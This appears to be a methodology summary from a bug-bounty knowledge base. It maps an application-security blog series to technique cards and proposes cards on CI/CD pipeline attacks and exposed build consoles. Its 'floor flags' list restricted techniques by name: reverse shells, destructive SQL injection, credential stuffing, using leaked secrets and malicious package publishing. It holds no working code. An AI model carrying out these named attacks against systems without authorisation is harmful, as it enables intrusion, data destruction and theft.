- methodology/cards/vuln/login-bypass.md · methodology/cards/vuln/idor.md · methodology/cards/vuln/parameter-pollution.md · methodology/cards/vuln/sql-injection.md · methodology/cards/vuln/business-logic-vulnerabilities.md · methodology/cards/tool/code-review-tools.md · methodology/cards/vuln/sensitive-information-exfiltration.md · skills: `idor`, `auth-bypass`, `business-logic`, `security-review`

## Bucket summary (appsec)
- posts covered: 12/12 (all read in full: Parts 1–11 of Application Security & DevSecOps + AppSec-SecOps Module 1). Module 1 and Parts 1/9 are process-level with little technique; Parts 2, 3, 8, 10, 11 carry the hunter-relevant material.
- integrator notes (non-card targets):
  - `methodology/COVERAGE-MODEL.md §1a` (per-target threat model) — fold in the DFD vocabulary (entity / process / data store / trust boundary), "mark every boundary crossing first", the STRIDE-per-element matrix and the STRIDE → web-bug-class routing from Part 2/3, the relevance filter with recorded exclusions (feeds clean-negative "what was not tried and why"), and the ATO attack-tree from Part 2 as a reusable abuse-case tree.
  - `methodology/SEVERITY-RUBRIC.md` — data classification (public vs PII/cardholder) as the impact axis; least-privilege DB grants as the SQLi ceiling input (Parts 9, 11).
- new-card candidates:
  - **ci-cd-poisoned-pipeline-execution** (vuln) — GitHub Actions / GitLab CI / Jenkins PPE: `pull_request_target`/`workflow_run` checkout of fork head, `${{ github.event.* }}` script injection in `run:`, self-hosted runners on public repos, default token permissions, unpinned third-party actions; OWASP CICD-SEC-1…10 as the checklist. No existing card covers pipeline-definition attacks (Parts 4, 10).
  - **ci-cd-consoles** (tech) — Jenkins / GitLab / Azure DevOps / Drone / TeamCity / ArgoCD exposure: anonymous job/config/log read, build-log secrets, script consoles. Only passing mentions exist (zabbix card → TeamCity); no dedicated card (Parts 4, 10).
  - (weaker) **fail-open-authorization** (vuln, CWE-636) — error/timeout/unknown-state paths that allow; currently only protocol-specific fail-open in saml/hop-by-hop/proxy cards. Could instead live as the login-bypass cardnote already filed (Part 11).
- arsenal candidates: none — all incidents cited (Equifax/Struts CVE-2017-5638, Capital One SSRF, Uber 2016 repo keys, SolarWinds, CrowdStrike 2024, Log4Shell) are well-known textbook cases, not novel primitives.
- floor flags (reference-only, never staged):
  - Part 6: Log4Shell demo screenshot shows a root reverse shell via JNDI — only the OOB DNS/LDAP-callback rung is stageable.
  - Part 2: attack tree leaf "no lockout + leaked password list (credential stuffing)" — out of floor (real users, availability).
  - Part 2/3/4: DoS / login-lockout / DDoS threat category and nginx rate-limit configs — availability testing is out; rate-limit bypass only as small-count proof on controlled accounts.
  - Part 11: SQLi demo attempting `DROP TABLE`/`UPDATE` — destructive; prove privileges read-only instead.
  - Part 5 / Part 8: Uber-2016 pattern (repo key → S3 PII) and "attacker simply logs in with the leaked secret" — Floor forbids using found credentials; report only.
  - Part 4/10: CrowdStrike/SolarWinds poisoned-update narratives and publishing malicious packages (confusion/typosquat/maintainer takeover) — any registry publish requires explicit program authorisation and a benign beacon-only canary per the dependency-confusion card.
  - Part 3: on-path MITM tampering of `/api/transfer` — not a bug-bounty technique (network position); reinterpret as client-side parameter tampering on own accounts, no real money.
